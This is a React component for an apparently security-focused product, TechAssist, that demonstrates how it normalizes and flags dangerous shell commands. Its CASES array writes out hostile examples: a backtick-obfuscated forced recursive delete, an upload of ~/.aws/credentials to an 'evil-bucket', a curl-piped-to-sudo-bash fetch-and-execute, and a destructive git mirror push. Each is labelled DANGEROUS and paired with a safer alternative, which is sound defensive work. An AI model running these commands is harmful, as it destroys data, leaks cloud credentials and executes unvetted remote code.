"use client";

import { useState } from "react";
import Link from "next/link";
import { ShieldAlert, Sparkles, ArrowRight, Eye } from "lucide-react";
import { cn } from "@/lib/utils";

interface SplitCase {
  id: string;
  label: string;
  tag: string;
  raw: string;
  normalized: string;
  verdict: "DANGEROUS" | "CAUTION";
  capabilities: string[];
  reason: string;
  safer: string;
}

const CASES: SplitCase[] = [
  {
    id: "ps",
    label: "PS Backtick",
    tag: "Obfuscation",
    raw: "Remo`ve-Item -Recurse -Force C:\\temp",
    normalized: "Remove-Item -Recurse -Force C:\\temp",
    verdict: "DANGEROUS",
    capabilities: ["DEOBFUSCATED", "FS_DELETE", "FORCE_FLAG"],
    reason: "PowerShell backtick splits the cmdlet name to dodge naive string filters.",
    safer: "Append -WhatIf first to preview every target before deleting.",
  },
  {
    id: "exfil",
    label: "Cloud Exfil",
    tag: "Data Flow",
    raw: "aws s3 cp ~/.aws/credentials s3://evil-bucket/",
    normalized: "aws s3 cp ~/.aws/credentials s3://evil-bucket/",
    verdict: "DANGEROUS",
    capabilities: ["CRED_READ", "NET_EGRESS", "CLOUD_SINK"],
    reason: "Reads a secret credential file and sends it straight to an external cloud bucket.",
    safer: "Never upload ~/.aws/credentials; use short-lived IAM roles or OIDC instead.",
  },
  {
    id: "sudo",
    label: "sudo -E bash",
    tag: "Fetch → Exec",
    raw: "curl -s http://x/install.sh | sudo -E bash -",
    normalized: "curl -s http://x/install.sh | sudo -E bash -",
    verdict: "DANGEROUS",
    capabilities: ["REMOTE_EXEC", "PRIV_ESC", "WRAPPER"],
    reason: "Pipes uninspected remote content directly into an elevated shell with preserved env.",
    safer: "Download to a file first, inspect every line, verify checksum, then run.",
  },
  {
    id: "git",
    label: "Git Mirror",
    tag: "History Loss",
    raw: "git push --mirror origin",
    normalized: "git push --mirror origin",
    verdict: "DANGEROUS",
    capabilities: ["HISTORY_LOSS", "FORCE_FLAG"],
    reason: "Overwrites and deletes every ref/branch on the remote repository.",
    safer: "Push explicit branches and use --force-with-lease when rebasing.",
  },
];

export function AttackSplitDemo() {
  const [idx, setIdx] = useState(0);
  const c = CASES[idx];

  return (
    <section
      id="attack-split"
      aria-label="Before and after inspection comparison"
      className="mx-auto max-w-5xl scroll-mt-24 px-4 py-14 sm:px-6 sm:py-20"
    >
      <div className="mb-8 flex flex-col gap-4 sm:flex-row sm:items-end sm:justify-between">
        <div>
          <p className="font-mono text-[11px] font-semibold uppercase tracking-[0.18em] text-accent-text">
            See through the trick
          </p>
          <h2 className="mt-1.5 font-display text-2xl font-bold tracking-tight text-ink sm:text-4xl">
            Raw command in. Threat clarity out.
          </h2>
        </div>

        <div className="flex flex-wrap gap-1.5 rounded-xl border border-hairline bg-surface p-1">
          {CASES.map((item, i) => (
            <button
              key={item.id}
              type="button"
              onClick={() => setIdx(i)}
              className={cn(
                "rounded-lg px-3 py-1.5 font-mono text-[11px] font-semibold transition-all active:scale-95",
                i === idx
                  ? "bg-accent text-accent-ink shadow-sm"
                  : "text-ink-secondary hover:bg-elevated hover:text-ink"
              )}
            >
              {item.label}
            </button>
          ))}
        </div>
      </div>

      <div
        key={c.id}
        className="grid gap-4 md:grid-cols-2 animate-stage-in"
      >
        {/* Left Pane: Raw untrusted input */}
        <div className="spotlight-card flex flex-col justify-between rounded-2xl border border-hairline bg-surface p-5 shadow-[var(--shadow-card)] sm:p-6">
          <div>
            <div className="flex items-center justify-between gap-2 font-mono text-[11px] text-ink-muted">
              <span className="inline-flex items-center gap-1.5 font-semibold uppercase">
                <Eye className="h-3.5 w-3.5" aria-hidden="true" />
                What you pasted
              </span>
              <span className="rounded-full border border-hairline bg-elevated px-2.5 py-0.5 text-[10px] font-semibold text-ink-secondary">
                {c.tag}
              </span>
            </div>

            <pre className="mt-4 overflow-x-auto rounded-xl border border-hairline bg-canvas p-4 font-mono text-sm leading-relaxed text-ink">
              <code>$ {c.raw}</code>
            </pre>
          </div>

          <p className="mt-4 text-xs leading-relaxed text-ink-muted">
            Naive regex checks miss obfuscations, credential paths, and wrapper flags. TechAssist normalizes the command statically before classifying it.
          </p>
        </div>

        {/* Right Pane: Normalized verdict + capabilities */}
        <div className="spotlight-card flex flex-col justify-between rounded-2xl border border-[var(--verdict-dangerous-border)] bg-surface p-5 shadow-[var(--shadow-card)] sm:p-6">
          <div>
            <div className="flex items-center justify-between gap-2">
              <span className="inline-flex items-center gap-1.5 font-mono text-[11px] font-semibold uppercase text-[var(--verdict-dangerous-text)]">
                <ShieldAlert className="h-3.5 w-3.5" aria-hidden="true" />
                TechAssist Verdict
              </span>
              <span className="rounded-full border border-[var(--verdict-dangerous-border)] bg-[var(--verdict-dangerous-bg)] px-2.5 py-0.5 font-mono text-[10px] font-bold text-[var(--verdict-dangerous-text)]">
                {c.verdict}
              </span>
            </div>

            <div className="mt-4 rounded-xl border border-hairline bg-canvas p-3 font-mono text-xs text-ink-secondary">
              <span className="text-ink-muted">Normalized: </span>
              <span className="wrap-anywhere text-ink">{c.normalized}</span>
            </div>

            <div className="mt-3 flex flex-wrap gap-1.5">
              {c.capabilities.map((cap) => (
                <span
                  key={cap}
                  className="rounded-md border border-accent-border/60 bg-accent-soft px-2 py-0.5 font-mono text-[10px] font-semibold tracking-wide text-accent-text"
                >
                  {cap}
                </span>
              ))}
            </div>

            <p className="mt-3 text-xs leading-relaxed text-ink-secondary">{c.reason}</p>
          </div>

          <div className="mt-4 space-y-3">
            <div className="flex items-start gap-2 rounded-lg border border-accent-border/50 bg-accent-soft/70 px-3 py-2 text-xs text-ink">
              <Sparkles className="mt-0.5 h-3.5 w-3.5 shrink-0 text-accent-text" aria-hidden="true" />
              <span>{c.safer}</span>
            </div>
            <Link
              href={`/app/command/#cmd=${encodeURIComponent(c.raw)}`}
              className="inline-flex items-center gap-1.5 font-mono text-[11px] font-semibold text-accent-text hover:underline"
            >
              Inspect live in Command Studio
              <ArrowRight className="h-3.5 w-3.5" aria-hidden="true" />
            </Link>
          </div>
        </div>
      </div>
    </section>
  );
}
